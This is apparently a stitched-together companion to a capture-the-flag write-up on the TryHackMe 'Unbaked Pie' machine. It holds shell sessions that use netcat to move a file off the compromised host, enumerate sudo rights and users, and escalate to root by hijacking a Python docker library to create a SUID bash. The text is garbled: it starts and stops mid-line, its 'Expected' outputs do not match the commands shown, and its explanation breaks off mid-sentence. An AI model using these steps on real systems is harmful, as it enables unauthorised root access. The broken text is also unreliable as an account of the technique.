└> nc -lnvp 4444 > payload.png
listening on [any] 4444 ...

ramsey@unbaked:~$ nc {target_ip} 4444 < payload.png
```

**Expected:** ramsey@unbaked:~$ sudo -l
[sudo] password for ramsey: 
Matching Defaults entries for ramsey on unbaked:
 env_reset, mail_badpass,
 secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User ramsey may run the following commands on unbaked:
 (oliver) /usr/bin/python /home/ramsey/vuln.py
...
ramsey@unbaked:~$ cat /etc/passwd | grep '/bin/bash'
root:x:0:0:root:/root:/bin/bash
ramsey:x:1001:1001::/home/ramsey:/bin/bash
oliver:x:1002:1002::/home/oliver:/bin/bash

ramsey@unbaked:~$ ls -lah /home
total 16K
drwxr-xr-x 4 root root 4.0K Oct 3 2020 .
drwxr-xr-x 23 root root 4.0K Oct 3 2020 ..
drwxr-xr-x 3 oliver oliver 4.0K Oct 3 2020 oliver
drwxr-xr-x 5 ramsey ramsey 4.0K Oct 6 2020 ramsey
...
ramsey@unbaked:~$ netstat -tunlp
[...]
Proto Recv-Q Send-Q Local Address Foreign Address State PID/Program name
tcp 0 0 0.0.0.0:22 0.0.0.0:* LISTEN - 
tcp 0 0 127.0.0.1:36829 0.0.0.0:* LISTEN - 
tcp6 0 0 :::5003 :::* LISTEN - 
tcp6 0 0 :::22 :::* LISTEN - 
udp 0 0 0.0.0.0:68 0.0.0.0:* -
...
ramsey@unbaked:~$ ls -lah
total 48K
drwxr-xr-x 5 ramsey ramsey 4.0K Oct 6 2020 .
drwxr-xr-x 4 root root 4.0K Oct 3 2020 ..
-rw------- 1 root root 1 Oct 5 2020 .bash_history
-rw-r-

### analysis: Host oliver to Host root

Sudo permission: User oliver can run /usr/bin/python /opt/dockerScript.py as root! Also, we can set an environment variable. /opt/dockerScript.py: This Python script will: 1. Using docker.from_env() to connect using the default socket or the configuration in the environment variable 2. Using client.containers.run() to run the specified container Armed with above information, we can hijack the docker library! To do so, we can create an evil docker Python script: This Python script will add a SUID

```bash
oliver@unbaked:~$ sudo -l
Matching Defaults entries for oliver on unbaked:
 env_reset, mail_badpass,
 secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User oliver may run the following commands on unbaked:
 (root) SETENV: NOPASSWD: /usr/bin/python /opt/dockerScript.py
```

**Expected:** oliver@unbaked:/dev/shm$ /bin/bash -p
bash-4.3# whoami;hostname;id;ip a
root
unbaked
uid=1002(oliver) gid=1002(oliver) euid=0(root) egid=0(root) groups=0(root),1002(oliver),1003(sysadmin)
1: lo:

mtu 65536 qdisc noqueue state UNKNOWN group default qlen 1
 link/loopback 00:00:00:00:00:00 brd 00:00:00:00:00:00
 inet 127.0.0.1/8 scope host lo
 valid_lft forever preferred_lft forever
 inet6 ::1/128 scope host 
 valid_lft forever preferred_lft forever
2: eth0:

mtu 9001 qdisc pfifo_fast state UP group default qlen 1000
 link/ether 02:9d:2a:2d:05:b3 brd ff:ff:ff:ff:ff:ff
 inet {target_ip}/16 brd {target_ip} scope global eth0
 valid_lft forever preferred_lft forever
 inet6 fe80::9d:2aff:fe2d:5b3/64 scope link 
 valid_lft forever preferred_lft forever
3: docker0:

mtu 1500 qdisc noqueue state UP group default 
 link/ether 02:42:40:ad:94:49 brd ff:ff:ff:ff:ff:ff
 inet {target_ip}/16 brd {target_ip} scope global docker0
 valid_lft forever preferred_lft forever
 inet6 fe80::42:40ff:fead:9449/

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `TryHackMe/Unbaked-Pie/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/TryHackMe/Unbaked-Pie/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
